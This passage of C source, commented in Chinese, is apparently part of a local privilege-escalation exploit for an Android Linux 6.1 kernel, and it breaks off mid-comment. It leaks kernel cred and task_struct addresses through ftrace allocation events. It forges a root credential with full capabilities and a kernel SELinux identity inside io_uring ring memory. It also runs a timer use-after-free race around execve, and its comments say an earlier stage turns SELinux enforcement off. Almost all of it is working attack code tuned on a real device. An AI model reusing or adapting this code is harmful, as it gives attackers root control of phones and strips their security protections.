    uint64_t first_site = 0, first_site_cs = 0;   /* 第一条 call_site 精确命中 */
    uint64_t site_pid = 0, site_pid_cs = 0;       /* 精确命中且 pid 对得上 */
    uint64_t pick_pid_site = 0, pick_site_site = 0;  /* 命中记录的 call_site（校准用） */
    uint32_t want_pid;

    *out = 0;
    if (!buf) return -1;
    fd = open(TRACE "/per_cpu/cpu0/trace_pipe_raw",
              O_RDONLY | O_NONBLOCK | O_CLOEXEC);
    if (fd < 0) {
        STAGE_LOG("打不开 trace_pipe_raw errno=%d (%s)", errno, strerror(errno));
        return -1;
    }
    while (used + 4096 < (8U << 20)) {
        ssize_t got = read(fd, buf + used, (8U << 20) - used);
        if (got <= 0) break;
        used += (size_t)got;
    }
    close(fd);
    /* trace_entry.pid 就在 call_site 前 4 字节。SELinux 常把
     * events/.../filter 设成不可写（EACCES），内核不肯替我们过滤；但 raw
     * 每条记录自带 pid，只要 i 真落在 call_site 上，i-4 就是分配者。
     * cred_child 在窗口内只做一次 capset，pid 一锁就不会再抓到别人
     * 176 字节的 slab。 */
    want_pid = (uint32_t)g_cred_child_pid;
    for (i = 4; i + 40 <= used; i++) {
        uint64_t ptr, req, cs;
        uint32_t pid;
        int hit_site;

        memcpy(&cs, buf + i, 8);
        hit_site = (site && cs == site);
        if (!hit_site && !kernel_text_like(cs)) continue;
        memcpy(&req, buf + i + 16, 8);
        if (!hit_site && req != P.cred_size) continue;
        memcpy(&ptr, buf + i + 8, 8);
        if ((ptr >> 48) != 0xffff || (ptr & 7)) continue;
        memcpy(&pid, buf + i - 4, 4);
        if (hit_site) {
            by_site++;
            if (!first_site) { first_site = ptr; first_site_cs = cs; }
            if (pid == want_pid && !site_pid) {
                site_pid = ptr; site_pid_cs = cs; by_site_pid++;
            }
        } else if (pid == want_pid) { by_pid++;  pick_pid = ptr; pick_pid_site = cs; }
        else                        { by_any++;  pick_any = ptr; }
    }
    /* 优先级：精确命中且 pid 对得上 > pid 对得上 > 第一条精确命中 > 弱匹配。
     * 原来取的是「最后一条精确命中」：--cred-only 的窗口只有一次 capset，
     * 最后一条就是它；但 E1 的窗口长得多，别的进程也会在 prepare_creds 里
     * 分配 cred，取最后一条等于随机挑一个别人的。 */
    pick = site_pid ? site_pid
         : (pick_pid ? pick_pid : (first_site ? first_site : pick_any));
    pick_site_site = site_pid ? site_pid_cs : first_site_cs;
    STAGE_LOG("raw=%zu by_site=%d(needle=%#" PRIx64 ") site_pid=%d by_pid=%d"
              " by_any=%d filter=%d pick=%#" PRIx64, used, by_site, site,
              by_site_pid, by_pid, by_any, g_kmem_filter_ok, pick);
    /* by_site=0 但 by_pid 命中时：把那条真实记录的 call_site 打出来，
     * 减掉 g_slide 就是本机 6.1.134-g5b336363ebad 的真实 cred_link。
     * cred 写原语能否命中，全押在 needle 对不对上，这个数必须量出来。 */
    if (!by_site && by_pid && pick_pid_site) {
        STAGE_LOG("[校准] 真机 cred_link=%#" PRIx64 " (cs=%#" PRIx64
                  " - slide=%#" PRIx64 ")；builtin=%#" PRIx64 " 差=%+lld",
                  pick_pid_site - g_slide, pick_pid_site, g_slide,
                  P.cred_link,
                  (long long)(pick_pid_site - g_slide) - (long long)P.cred_link);
    }
    if (pick_site_site)
        STAGE_LOG("[校准] by_site 命中 cs=%#" PRIx64 " -> link=%#" PRIx64,
                  pick_site_site, pick_site_site - g_slide);
    if (!pick) return -1;
    *out = pick;
    return 0;
}

static uint64_t collect_cred_ptr(void)
{
    static const char *paths[] = {
        TRACE "/per_cpu/cpu0/trace",
        TRACE "/trace",
    };
    uint64_t strong = 0, link = 0, weak = 0;
    int pi;

    for (pi = 0; pi < 2; pi++) {
        char line[1024];
        FILE *file;
        unsigned long total = 0, kmem = 0, withptr = 0;
        int shown = 0, shown_other = 0;

        file = fopen(paths[pi], "r");
        if (!file) {
            STAGE_LOG("打不开 %s errno=%d (%s)", paths[pi], errno,
                      strerror(errno));
            continue;
        }
        while (fgets(line, sizeof(line), file)) {
            const char *p, *q;
            uint64_t ptr, site;
            unsigned long req;

            total++;
            if (!strstr(line, "kmem_cache_alloc")) {
                if (!shown_other && strstr(line, "cred")) {
                    shown_other = 1;
                    line[strcspn(line, "\r\n")] = 0;
                    STAGE_LOG("样本(非kmem,含cred)=%.160s", line);
                }
                continue;
            }
            kmem++;
            if (shown < 3) {
                line[strcspn(line, "\r\n")] = 0;
                STAGE_LOG("样本=%.200s", line);
                shown++;
            }
            p = strstr(line, "ptr=0x");
            if (!p) continue;
            ptr = strtoull(p + 6, NULL, 16);
            withptr++;
            if ((ptr >> 48) != 0xffff || (ptr & 7)) continue;
            if (strstr(line, "prepare_creds")) { strong = ptr; continue; }
            q = strstr(line, "call_site=0x");
            if (q) {
                site = strtoull(q + 10, NULL, 16);
                if (site == P.cred_link) link = ptr;
            }
            q = strstr(line, "bytes_req=");
            if (!q) continue;
            req = strtoul(q + 10, NULL, 10);
            if (req == P.cred_size) weak = ptr;
        }
        fclose(file);
        STAGE_LOG("%s 行=%lu kmem=%lu 带ptr=%lu | sym=%#" PRIx64
                  " link(%#" PRIx64 ")=%#" PRIx64 " size(%u)=%#" PRIx64,
                  pi ? "trace" : "cpu0", total, kmem, withptr, strong,
                  P.cred_link, link, P.cred_size, weak);
        /* cpu0 有记录就停；空则回退全局，区分"没记录"与"落到别的核"。 */
        if (kmem > 0) break;
    }
    return strong ? strong : (link ? link : weak);
}

static int leak_cred_addr(uint64_t *out)
{
    uint64_t ptr = 0;

    *out = 0;
    write_file(TRACE "/tracing_on", "0\n");
    if (write_file_mode(TRACE "/trace", "", O_TRUNC))
        STAGE_LOG("清空 trace 失败 errno=%d", errno);
    /* 64KB 只够几百条，RPC 往返期间 cpu0 的分配有上千条，会被环覆盖。 */
    if (write_file(TRACE "/buffer_size_kb", "16384\n"))
        STAGE_LOG("buffer_size_kb 不可写 errno=%d（沿用默认）", errno);

    /* 先上 pid filter 再 arm。filter 一条都不命中时事件照样能开，
     * 只是 raw 变空，不会像 enable 那样卡在 soft-disabled。
     * Android 的 SELinux 常把 filter 设成不可写（EACCES），这不是错误：
     * collect_cred_ptr_raw() 会退到记录内的 trace_entry.pid 做同样的事。 */
    if (kmem_pid_filter(g_cred_child_pid))
        LOG_V1("[cred] filter 不可写 errno=%d，改用记录内 pid 过滤", errno);
    else
        LOG_V1("[cred] kmem_cache_alloc filter=common_pid==%d",
               (int)g_cred_child_pid);

    if (arm_kmem_cache_alloc()) goto out;
    {
        int st = kmem_event_enabled();
        if (st == 0) {
            STAGE_LOG("kmem_cache_alloc 明确回读为 0（三条路都没启用），放弃本轮");
            disarm_kmem_cache_alloc();
            goto out;
        }
        /* -1 是「读不到」，2 是 trigger 借道；两种都按已启用继续，
         * 有没有记录交给下面的 raw / 文本回退按事实判定。 */
        if (st < 0)
            LOG_V1("[cred] enable 回读不可用，按已启用继续（由采集结果判定）");
    }
    if (write_file(TRACE "/tracing_on", "1\n")) {
        STAGE_LOG("tracing_on 打不开 errno=%d", errno);
        disarm_kmem_cache_alloc();
        goto out;
    }
    if (cred_child_capset()) {
        write_file(TRACE "/tracing_on", "0\n");
        disarm_kmem_cache_alloc();
        goto out;
    }
    write_file(TRACE "/tracing_on", "0\n");
    if (collect_cred_ptr_raw(&ptr))
        ptr = 0;
    disarm_kmem_cache_alloc();
    write_file(TRACE "/buffer_size_kb", "7\n");
    kmem_pid_filter_clear();
    if (!ptr) {
        /* raw 没取到：再扫一遍文本 trace，把符号名和哈希 ptr 打出来定位 */
        (void)collect_cred_ptr();
        STAGE_LOG("raw 与文本都没有可用的 cred 分配");
        return -1;
    }
    *out = ptr;
    return 0;

out:
    kmem_pid_filter_clear();
    return -1;
}

/* ==========================================================================
 * [3.5] io_uring ring buffer 假 cred 页
 *
 * 视频方案的核心：io_uring_setup() 会用 io_pages_map() 分配一块 order 页，
 * 并把 io_rings 元数据放在页首；用户态 mmap(IORING_OFF_SQ_RING) 映射的是
 * 同一块物理页，且内核只使用元数据到 sq_array 末尾（used）为止，后面的
 * padding 不属于任何 ring 字段。把假 cred 放进 padding，用户态随时可改，
 * 内核只通过 task->cred 读它。
 *
 * 这里选 entries=64 + IORING_SETUP_CQE32 是为了让 ring 和 sqes 的分配阶数
 * 不同：CQE32 下 rings 大小 = ALIGN((64 + 128*16)*2, 64) + 64*4 = 4480B
 * -> order=1（8KB，__GFP_ACCOUNT），而 sqes = 64*64 = 4096B -> order=0。
 * 所以短窗口里本 pid 唯一的一条 order=1 + ACCOUNT 的 mm_page_alloc 就是
 * rings 页，PFN 不会和 sqes 混淆。
 *
 * 生命周期：不能在 stage_c 之前建 ring —— 那时 SELinux 还在 Enforcing，
 * shell 域没有 io_uring anon_inode 权限，io_uring_setup 返回 EACCES。
 * 改为 stage_d 关闭 SELinux 之后再调用 io_uring_prepare_cred()，并 fork 一个
 * 常驻 uring-holder 继承 ring fd 与 mmap，钉住整块页直到设备重启。
 * ========================================================================== */
static int g_uring_fill_cred(uint64_t node_kva, int during_plant)
{
    unsigned char *c, *blob;
    uint64_t *q;

    if (!g_uring_ready || !g_uring_map || !g_uring_cred_user)
        return -1;
    if (g_uring_blob_off + 32 > g_uring_map_len ||
        g_uring_cred_off + P.cred_size > g_uring_map_len)
        return -1;
    /* 偏移表里 cred 字段必须在 cred_size 内，否则写越界会污染页尾或
     * 别的映射；失败时由调用方回退到 skb 页方案。 */
    if ((size_t)P.cred_off_security + 8 > P.cred_size ||
        (size_t)P.cred_off_user + 8 > P.cred_size ||
        (size_t)P.cred_off_user_ns + 8 > P.cred_size ||
        (size_t)P.cred_off_ucounts + 8 > P.cred_size ||
        (size_t)P.cred_off_groups + 8 > P.cred_size ||
        (size_t)P.cred_cap_amb + 8 > P.cred_size)
        return -1;

    c = g_uring_cred_user;
    blob = (unsigned char *)g_uring_map + g_uring_blob_off;
    memset(c, 0, P.cred_size);
    memset(blob, 0, 32);

    q = (uint64_t *)c;
    q[0] = 0;                                  /* usage = 0 */
    /* rb_erase_augmented 走完前，+8 是假 rb_node 的 rb_right，必须等于
     * 当前 victim 的 node_kva，rb_next 才会在第一步比较就成立、爬到
     * cred_kva 后因 cred[0]==0 返回 NULL，leftmost 被清空，cleanup 收工。
     * 但 __rb_change_child() 随后会把 &task->cred 写进 cred+8；UAF 返回后
     * 用 during_plant=0 再调一次本函数，把 cred+8..+16 的垃圾清掉。 */
    q[1] = during_plant ? node_kva : 0;
    q[2] = 0;

    *(uint64_t *)(c + P.cred_cap_inh)  = 0;
    *(uint64_t *)(c + P.cred_cap_perm) = g_cap_mask;
    *(uint64_t *)(c + P.cred_cap_eff)  = g_cap_mask;
    *(uint64_t *)(c + P.cred_cap_bset) = g_cap_mask;
    *(uint64_t *)(c + P.cred_cap_amb)  = 0;
    *(uint64_t *)(c + P.cred_off_security) = g_uring_page_kva + g_uring_blob_off;
    *(uint32_t *)(blob + 0x00) = 1;            /* tsec->osid = SECINITSID_KERNEL */
    *(uint32_t *)(blob + 0x04) = 1;            /* tsec->sid  = SECINITSID_KERNEL */
    *(uint64_t *)(c + P.cred_off_user)     = slide_addr(P.root_user);
    *(uint64_t *)(c + P.cred_off_user_ns)  = slide_addr(P.user_ns);
    *(uint64_t *)(c + P.cred_off_ucounts)  = slide_addr(P.ucounts);
    *(uint64_t *)(c + P.cred_off_groups)   = slide_addr(P.groups);

    if (during_plant) {
        STAGE_LOG_V1("io_uring cred 填充：cred=%#" PRIx64 " node=%#" PRIx64
                     " caps perm=%#" PRIx64 " eff=%#" PRIx64 " bset=%#" PRIx64
                     " security=%#" PRIx64,
                     g_uring_cred_kva, node_kva,
                     *(uint64_t *)(c + P.cred_cap_perm),
                     *(uint64_t *)(c + P.cred_cap_eff),
                     *(uint64_t *)(c + P.cred_cap_bset),
                     *(uint64_t *)(c + P.cred_off_security));
    }
    return 0;
}

static int io_uring_prepare_cred(void)
{
    struct io_uring_params p;
    unsigned char *m = MAP_FAILED;
    size_t map_len = 0, used;
    uint64_t pfn = 0;
    int fd = -1, found = 0, err = 0;
    int ncpu, c;
    unsigned cred_off, blob_off;

    if (g_uring_ready) return 0;
    memset(&p, 0, sizeof(p));
    p.flags = IORING_SETUP_CQE32;

    /* 先清 trace，确保下面捕获到的只有 io_uring_setup 自己的分配。 */
    write_file(TRACE "/tracing_on", "0\n");
    disarm_all();
    (void)set_buffer_kb(256);
    if (arm_kmem_event("mm_page_alloc")) {
        STAGE_LOG("io_uring: 无法启用 mm_page_alloc trace，回退 skb 假 cred 页");
        goto fail;
    }
    if (trace_off_on()) {
        STAGE_LOG("io_uring: trace_off_on 失败，回退 skb 假 cred 页");
        goto fail;
    }
    (void)pin_cpu(0);
    fd = (int)syscall(SYS_io_uring_setup, 64u, &p);
    err = errno;
    write_file(TRACE "/tracing_on", "0\n");
    if (fd < 0) {
        STAGE_LOG("io_uring_setup(64, CQE32) 失败 errno=%d (%s)，回退 skb 假 cred 页",
                  err, strerror(err));
        goto fail;
    }

    ncpu = cpu_count();
    for (c = 0; c < ncpu; c++) {
        char path[128], line[768];
        FILE *f;
        snprintf(path, sizeof(path), TRACE "/per_cpu/cpu%d/trace", c);
        f = fopen(path, "r");
        if (!f) continue;
        while (fgets(line, sizeof(line), f)) {
            int who, ord, acct;
            uint64_t pp;
            if (!strstr(line, "mm_page_alloc:")) continue;
            who = parse_comm_pid(line);
            if (who != (int)getpid()) continue;
            ord = parse_order(line);
            acct = parse_gfp_account(line);
            pp = parse_pfn(line);
            LOG_V1("[uring] trace cpu=%d ord=%d acct=%d pfn=%#" PRIx64,
                   c, ord, acct, pp);
            if (ord == 1 && acct != 0 && pp != UINT64_MAX && pp != 0) {
                if (!found) pfn = pp;
                found++;
            }
        }
        fclose(f);
    }
    if (found != 1 || !pfn) {
        STAGE_LOG("io_uring: ring PFN 捕获异常 found=%d pfn=%#" PRIx64
                  "（要求唯一 order=1+ACCOUNT），回退 skb 假 cred 页",
                  found, pfn);
        goto fail;
    }

    used = (size_t)p.sq_off.array + (size_t)p.sq_entries * sizeof(uint32_t);
    if (p.sq_entries != 64 || p.cq_entries != 128 || used == 0 || used > 8192) {
        STAGE_LOG("io_uring: 参数异常 sq=%u cq=%u sq_array@%u used=%zu",
                  p.sq_entries, p.cq_entries, p.sq_off.array, used);
        goto fail;
    }
    map_len = ((used + 4095u) / 4096u) * 4096u;
    m = mmap(NULL, map_len, PROT_READ | PROT_WRITE, MAP_SHARED, fd,
             IORING_OFF_SQ_RING);
    if (m == MAP_FAILED) {
        STAGE_LOG("io_uring: mmap ring 失败 errno=%d (%s)", errno, strerror(errno));
        goto fail;
    }
    if ((size_t)p.sq_off.ring_entries + 4 > map_len ||
        (size_t)p.cq_off.ring_entries + 4 > map_len ||
        *(uint32_t *)(m + p.sq_off.ring_entries) != p.sq_entries ||
        *(uint32_t *)(m + p.cq_off.ring_entries) != p.cq_entries) {
        STAGE_LOG("io_uring: mmap 内容校验失败（ring_entries/mask 对不上）");
        goto fail;
    }

    cred_off = (unsigned)((used + 63u) & ~(size_t)63u);
    if ((size_t)cred_off + P.cred_size > map_len) {
        STAGE_LOG("io_uring: padding 不够放 cred（used=%zu cred_off=%u size=%u len=%zu）",
                  used, cred_off, P.cred_size, map_len);
        goto fail;
    }
    blob_off = (unsigned)(((size_t)cred_off + P.cred_size + 7u) & ~(size_t)7u);
    if ((size_t)blob_off + 32 > map_len) {
        STAGE_LOG("io_uring: padding 不够放 SELinux blob（blob_off=%u len=%zu）",
                  blob_off, map_len);
        goto fail;
    }
    /* 只清 padding，绝不能 memset 页首的 io_rings 元数据。 */
    memset(m + cred_off, 0, map_len - cred_off);

    g_uring_fd = fd;
    g_uring_map = m;
    g_uring_map_len = map_len;
    g_uring_cred_off = cred_off;
    g_uring_blob_off = blob_off;
    g_uring_cred_user = m + cred_off;
    g_uring_page_kva = P.page_offset + (pfn << 12);
    g_uring_cred_kva = g_uring_page_kva + cred_off;
    g_uring_ready = 1;
    if (g_uring_fill_cred(0, 0)) {
        g_uring_ready = 0;
        g_uring_fd = -1;
        g_uring_map = NULL;
        g_uring_cred_user = NULL;
        STAGE_LOG("io_uring: 假 cred 字段填充失败（偏移表越界），回退 skb 假 cred 页");
        goto fail;
    }
    STAGE_LOG("io_uring 假 cred 页就绪：fd=%d pfn=%#" PRIx64 " map=%p len=%zu"
              " used=%zu cred_off=%#x blob_off=%#x cred_kva=%#" PRIx64,
              fd, pfn, (void *)m, map_len, used, cred_off, blob_off,
              g_uring_cred_kva);
    disarm_all();
    return 0;

fail:
    if (m != MAP_FAILED) munmap(m, map_len);
    if (fd >= 0) close(fd);
    disarm_all();
    return -1;
}

static pid_t spawn_uring_holder(void)
{
    pid_t p = fork();
    if (p != 0) {
        if (p > 0) g_uring_holder_pid = p;
        return p;
    }
    prctl(PR_SET_PDEATHSIG, 0);
    setpgid(0, 0);
    signal(SIGHUP,  SIG_IGN);
    signal(SIGINT,  SIG_IGN);
    signal(SIGQUIT, SIG_IGN);
    signal(SIGTERM, SIG_IGN);
    signal(SIGPIPE, SIG_IGN);
    signal(SIGUSR1, SIG_IGN);
    set_proc_name("uring");
    for (;;) pause();
}

static int task_size_in_window(uint64_t v)
{
    if (!P.task_struct_size) return 0;
    return v >= P.task_struct_size &&
           v <= (uint64_t)P.task_struct_size + TASK_VENDOR_EXTRA_MAX;
}

static int stage_c_leak_task(void)
{
    uint8_t *buf = raw_buf(4U << 20);
    uint64_t want_site = P.task_alloc_link ? slide_addr(P.task_alloc_link) : 0;
    int hits = 0, by_site = 0, by_size = 0, have_site = 0;
    size_t total_raw = 0, n_scan = 0;
    size_t n_drop_addr = 0, n_drop_size = 0, n_drop_pid = 0, n_drop_match = 0;
    if (!buf) return -1;

    if (pipe(g_wake) || pipe(g_report)) return -1;

    /* io_uring ring 不能在 fork cred_child 之前建：此时 SELinux 仍在
     * Enforcing，shell 域没有 io_uring anon_inode 权限，io_uring_setup()
     * 会直接 EACCES。等 stage_d 把 selinux_enforcing 写成 0 之后，再由
     * main 建 ring 并 fork 常驻 uring-holder 钉住页。 */

    /* 对齐校准 A/B 的启用仪式。在「直接写 enable 被拒、必须走 rss_stat
     * trigger 回退」的 ROM 上，enable_event 规则要等 rss_stat 命中才真正把
     * 事件打开；A/B 靠成批量活动持续触发，而早期版本这里只有一次 fork，事件
     * 往往还没启用就关了 tracing，raw 全空 -> hits=0。另外校准 B 结束时
     * disarm_all() 把 buffer_size_kb 压到 7，不恢复的话 fork 期间的记录
     * 会被瞬间挤掉。 */
    disarm_all();
    write_file(TRACE "/buffer_size_kb", "16384\n");
    if (arm_kmem_cache_alloc()) return -1;
    write_file(TRACE "/events/kmem/rss_stat/enable", "1\n");
    for (int i = 0; i < 32; i++) kick_rss();
    /* 轻量预热：确认 slab 事件已真正启用；随后清空噪声，只留 fork 的记录 */
    timer_probe(64, 0);
    write_file_mode(TRACE "/trace", "", O_TRUNC);
    if (trace_off_on()) return -1;

    /* 这次 fork 同时干两件事：制造一次 task_struct slab 分配供 trace 捕获，
     * 并留下常驻的 cred_child 作为后续伪造 cred 的持有者。 */
    g_cred_child_pid = fork();
    if (g_cred_child_pid == 0) cred_child();
    if (g_cred_child_pid < 0) return -1;
    close(g_wake[0]); close(g_report[1]);
    g_wake[0] = g_report[1] = -1;
    /* 给 cred_child 进入 mlockall/日志、以及 fork 内 slab 记录落进 ring
     * buffer 留出时间，避免父进程过早关 tracing 把唯一一条记录截断。 */
    {
        struct timespec nap = { .tv_sec = 0, .tv_nsec = 30000000L };
        nanosleep(&nap, NULL);
    }
    write_file(TRACE "/tracing_on", "0\n");

    for (int cpu = 0; cpu < cpu_count(); cpu++) {
        size_t used = capture_raw_cpu(cpu, buf, 4U << 20);
        total_raw += used;
        LOG_V1("[task] cpu%d raw=%zu 字节", cpu, used);
        for (size_t i = 8; i + 40 <= used; i++) {
            uint64_t site = rd_u64(buf + i);
            uint64_t ptr  = rd_u64(buf + i + 8);
            uint64_t req  = rd_u64(buf + i + 16);
            uint64_t alloc= rd_u64(buf + i + 24);
            uint32_t owner;
            int match;
            n_scan++;
            if ((site >> 48) != 0xffff || (ptr >> 48) != 0xffff || (ptr & 7))
                { n_drop_addr++; continue; }
            if (req < 8 || req > (1U << 22)) { n_drop_size++; continue; }
            memcpy(&owner, buf + i - 4, 4);          /* trace_entry.pid */
            if ((pid_t)owner != getpid()) { n_drop_pid++; continue; }
            /* 判据 1（确定性）：call_site == copy_process 分配点 */
            if (want_site && site == want_site) { match = 1; by_site++; }
            /* 判据 2（兜底）：bytes_req/alloc 落在 task_struct 尺寸窗口内 */
            else if (task_size_in_window(req) ||
                     (task_size_in_window(alloc) && !(alloc & 63))) { match = 2; by_size++; }
            else { n_drop_match++; continue; }
            if (match == 1) { g_task = ptr; have_site = 1; }
            else if (!have_site) g_task = ptr;
            hits++;
        }
    }
    disarm_kmem_cache_alloc();
    write_file(TRACE "/tracing_on", "0\n");
    LOG_V1("[task] raw 合计=%zu 扫描=%zu 丢弃(地址=%zu/尺寸=%zu/pid=%zu/判据=%zu)"
           " want_site=%#" PRIx64 " 窗口=%#" PRIx64 "..%#" PRIx64,
           total_raw, n_scan, n_drop_addr, n_drop_size, n_drop_pid, n_drop_match,
           want_site, (uint64_t)P.task_struct_size,
           (uint64_t)P.task_struct_size + TASK_VENDOR_EXTRA_MAX);
    STAGE_LOG("hits=%d by_site=%d by_size=%d task=%#" PRIx64,
              hits, by_site, by_size, g_task);
    return hits ? 0 : -1;
}

/* ==========================================================================
 * [4] UAF 竞态窗口（漏洞核心）
 *
 * 四个角色：
 *   locker ×3 : 对 50000 个 VMA 反复 mprotect(PROT_NONE<->PROT_READ)，
 *               让 execve 的 mmap 拆除路径变慢，撑开竞态窗口；
 *   killer    : 轮询 tgkill(tgid, exec_tid, 0) 直到 exec 线程消失(ESRCH)，
 *               随即 tgkill(tgid, tgid, SIGKILL) 把整个线程组打死；
 *   exec_fn   : 造 2048 个 timer（第 1024 个 armed，1 小时后到期），
 *               等 locker 进入 mprotect 后 execve("/proc/self/exe")；
 *   main.c 顶部的 --exec-ok 快退分支必须存在，否则子进程会重跑整个利用，
 *               毁掉这个窗口。
 * ========================================================================== */
#define NVMA 50000
#define HELPER_STACK (1 << 20)

static int      g_fast;          /* PLANT_FAST / --fast：缩短回填等待轮数 */
static _Atomic int g_go, g_stop, g_lockers, g_in_mprotect, g_exec_tid, g_mprotect_reported;
static void *g_vmas;
static size_t g_vmalen;

/* exec_ret：execve 返回时的 errno（正常替换映像时该字段永远保持 0）。
 * execve 一旦返回，说明 exit_itimers() 之后的映像加载/启动失败，写原语
 * 可能已经落地；此时绝不能 _exit()，否则 release_task 会遍历被改坏的
 * timerqueue 红黑树。 */
struct ipc { atomic_int phase; atomic_int will_exec; atomic_int exec_ret;
             int helpers[4]; int nhelpers; };
static struct ipc *ipc;

static int prepare_vmas(void)
{
    long page = 4096;
#ifdef SYS_memfd_create
    int fd = (int)syscall(SYS_memfd_create, "v", MFD_CLOEXEC);
#else
    int fd = -1;
#endif
    void *base;
    if (fd < 0 || ftruncate(fd, page)) return -1;
    g_vmalen = (size_t)NVMA * (size_t)page;
    base = mmap(NULL, g_vmalen, PROT_NONE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (base == MAP_FAILED) return -1;
    for (int i = 0; i < NVMA; i++) {
        void *at = (char *)base + (size_t)i * (size_t)page;
        if (mmap(at, (size_t)page, PROT_READ, MAP_SHARED | MAP_FIXED, fd, 0) != at)
            return -1;
    }
    close(fd);
    g_vmas = base;
    return 0;
}
static int spawn_helper(int (*fn)(void *), void *arg)
{
    void *stack = mmap(NULL, HELPER_STACK, PROT_READ | PROT_WRITE,
                       MAP_PRIVATE | MAP_ANONYMOUS | MAP_STACK, -1, 0);
    if (stack == MAP_FAILED) return -1;
    return clone(fn, (char *)stack + HELPER_STACK, CLONE_VM | SIGCHLD, arg);
}
static int locker_fn(void *arg)
{
    int prot = PROT_NONE;
    (void)arg;
    set_comm("locker");
    while (!atomic_load_explicit(&g_go, memory_order_acquire)) {
        if (atomic_load_explicit(&g_stop, memory_order_acquire)) return 0;
        sched_yield();
    }
    atomic_fetch_add_explicit(&g_lockers, 1, memory_order_release);
    while (!atomic_load_explicit(&g_stop, memory_order_acquire)) {
        int rc;
        atomic_store_explicit(&g_in_mprotect, 1, memory_order_release);
        rc = mprotect(g_vmas, g_vmalen, prot);
        atomic_store_explicit(&g_in_mprotect, 0, memory_order_release);
        if (rc && atomic_exchange_explicit(&g_mprotect_reported, 1,
                                           memory_order_relaxed) == 0)
            STAGE_LOG("mprotect 失败 errno=%d", errno);
        prot = prot == PROT_NONE ? PROT_READ : PROT_NONE;
    }
    return 0;
}
static int killer_fn(void *arg)
{
    int tgid = (int)(intptr_t)arg, old;
    set_comm("killer");
    /* 必须独占一个核：这个角色靠 tgkill(tid,0) 自旋探测「execve 的 de_thread
     * 已经把旧 tid 换掉」，探到之后只有微秒级余量开枪（新镜像正在装载）。
     * 之前这里没绑核，和 exec_fn(CPU0)、child_race(CPU1) 挤在同一个调度域，
     * 真机负载高时轮不到它跑 —— 于是 execve 整个跑完、落到 --exec-ok 的
     * _exit(0)，waitid 拿到 CLD_EXITED/0，日志里也没有「已发 SIGKILL」那行。
     * 绑到 CPU2（与 exec 不同核，才能持续自旋而不被 execve 的时间片挤掉），
     * 绑不上就算了，不能因为一个辅助线程让整轮失败。 */
    (void)pin_cpu(2);
    while (!(old = atomic_load_explicit(&g_exec_tid, memory_order_acquire))) {
        if (atomic_load_explicit(&g_stop, memory_order_acquire)) return 0;
        sched_yield();
    }
    for (;;) {
        if (syscall(SYS_tgkill, tgid, old, 0) < 0 && errno == ESRCH) break;
        if (atomic_load_explicit(&g_stop, memory_order_acquire)) return 0;
    }
    syscall(SYS_tgkill, tgid, tgid, SIGKILL);
    STAGE_LOG("已发 SIGKILL tgid=%d 旧 tid=%d", tgid, old);
    return 0;
}
static void *exec_fn(void *arg)
{
    struct sigevent ev, armed_ev;
    struct itimerspec spec;
    timer_t armed;
    int made = 0;
    char *argv[] = { (char *)"exploit-exec", (char *)"--exec-ok", NULL };
    (void)arg;
    set_comm("exec");
    memset(&ev, 0, sizeof(ev));            ev.sigev_notify = SIGEV_NONE;
    memset(&armed_ev, 0, sizeof(armed_ev)); armed_ev.sigev_notify = SIGEV_SIGNAL;
    armed_ev.sigev_signo = SIGRTMIN;
    memset(&spec, 0, sizeof(spec));        spec.it_value.tv_sec = 3600;

    if (pin_cpu(0)) _exit(116);
    while (atomic_load_explicit(&ipc->phase, memory_order_acquire) < 2) {
        if (atomic_load_explicit(&g_stop, memory_order_acquire)) _exit(124);
        sched_yield();
    }
    for (int i = 0; i < 2048; i++) {
        timer_t id;
        if (timer_create(CLOCK_THREAD_CPUTIME_ID,
                         i == 1024 ? &armed_ev : &ev, &id)) _exit(120);
        if (i == 1024) {
            armed = id;
            if (timer_settime(armed, 0, &spec, NULL)) _exit(120);
        }
        made++;
    }
    if (made < 2048) _exit(120);
    atomic_store_explicit(&g_exec_tid, (int)syscall(SYS_gettid), memory_order_release);
    atomic_store_explicit(&ipc->phase, 3, memory_order_release);
    while (atomic_load_explicit(&ipc->phase, memory_order_acquire) < 4) {
        if (atomic_load_explicit(&g_stop, memory_order_acquire)) _exit(125);
        sched_yield();
    }
    atomic_store_explicit(&g_go, 1, memory_order_release);
    while (atomic_load_explicit(&g_in_mprotect, memory_order_acquire) == 0) {
        if (atomic_load_explicit(&g_stop, memory_order_acquire)) _exit(123);
        sched_yield();
    }
    /* 触发点：execve 释放本线程组的 POSIX timer，armed timer 仍在到期路径上 */
    execve("/proc/self/exe", argv, NULL);
    _exit(122);
}
static int child_race(void)
{
    pthread_t exec_thread;
    sigset_t block;
    int tgid = (int)getpid();
    set_proc_name("race");
    sigemptyset(&block);
    sigaddset(&block, SIGRTMIN);
    sigprocmask(SIG_BLOCK, &block, NULL);
    if (prepare_vmas()) _exit(110);
    if (pin_cpu(1)) _exit(115);
    for (int i = 0; i < 3; i++) {
        int pid = spawn_helper(locker_fn, NULL);
        if (pid < 0) _exit(111);
        ipc->helpers[ipc->nhelpers++] = pid;
    }
    {
        int pid = spawn_helper(killer_fn, (void *)(intptr_t)tgid);
        if (pid < 0) _exit(112);
        ipc->helpers[ipc->nhelpers++] = pid;
    }
    if (pthread_create(&exec_thread, NULL, exec_fn, NULL)) _exit(114);
    atomic_store_explicit(&ipc->phase, 1, memory_order_release);
    for (;;) pause();
}
static int wait_phase(int want)
{
    for (int i = 0; i < 600; i++) {
        struct timespec nap = { .tv_nsec = 50000000 };
        if (atomic_load_explicit(&ipc->phase, memory_order_acquire) >= want) return 0;
        nanosleep(&nap, NULL);
    }
    return -1;
}
static void stop_helpers(void)
{
    int st;
    if (!ipc) return;
    /* 真凶修复：helper 是 clone(CLONE_VM|SIGCHLD) 出来的独立进程，旧代码
     * 只 kill(SIGKILL) 不 waitpid，4×N 个 helper 僵尸全部过继给 init；init
     * 作为 subreaper 回收时 release_task -> posix_cpu_timers_exit -> rb_next
     * 遍历被回填页写坏的 k_itimer 树 -> 解引用野地址 oops/reboot（真机
     * 6.1.134 ramoops 已证：崩在 PID1、x26=LIST_POISON2、故障址用户态野值）。
     * 这里 SIGKILL 后就地 reap，不让僵尸过继给 init。 */
    for (int i = 0; i < ipc->nhelpers && i < 4; i++) {
        if (ipc->helpers[i] > 0) {
            kill(ipc->helpers[i], SIGKILL);
            while (waitpid(ipc->helpers[i], &st, 0) < 0 && errno == EINTR) { }
            ipc->helpers[i] = -1;
        }
    }
}
/* 等待 race child 完成 execve 并进入 --exec-hold 的 SIGSTOP 常驻态。
 *
 * 不能再用 wait_zombie：写原语（__rb_erase_augmented 的 left-child 分支）把
